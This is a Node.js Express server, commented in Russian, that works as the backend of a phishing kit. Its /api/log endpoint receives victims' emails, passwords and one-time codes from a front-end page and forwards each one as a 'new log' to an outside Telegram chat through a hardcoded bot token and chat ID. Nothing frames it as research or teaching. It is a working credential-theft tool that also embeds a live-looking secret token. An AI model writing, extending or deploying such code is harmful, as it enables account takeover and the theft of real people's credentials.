const express = require('express');
const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static('public'));

// ТВОИ ДАННЫЕ
const TG_TOKEN = '9296177920:AAHCZ-2gXs1YrfinkjsY5qQqKp_71oXlbAQ';
const TG_CHAT_ID = '5720447582';

// Функция отправки в Телеграм
async function sendToTelegram(data) {
    const text = `🚨 *Новый лог!*\n\n📧 Почта: \`${data.email || '-'}\`\n🔑 Пароль: \`${data.password || '-'}\`\n🔢 Код: \`${data.code || '-'}\`\n📌 Шаг: ${data.step || '-'}`;
    
    try {
        const response = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TG_CHAT_ID,
                text: text,
                parse_mode: 'Markdown'
            })
        });
        
        const result = await response.json();
        if (result.ok) {
            console.log("✅ Лог отправлен в Телеграм");
        } else {
            console.error("❌ Ошибка от Телеграма:", result);
        }
    } catch (error) {
        console.error("❌ Ошибка сети:", error);
    }
}

// Прием данных с сайта
app.post('/api/log', (req, res) => {
    console.log("🔥 Новый запрос:", req.body);
    sendToTelegram(req.body); // Отправляем в ТГ
    res.json({ status: 'ok' });
});

// Заглушка для /admin
app.get('/admin', (req, res) => {
    res.send('<h1 style="font-family:sans-serif; text-align:center; margin-top:50px;">Все логи летят в Telegram! 😎</h1>');
});

app.listen(PORT, () => {
    console.log(`Сервер запущен на http://localhost:${PORT}`);
});
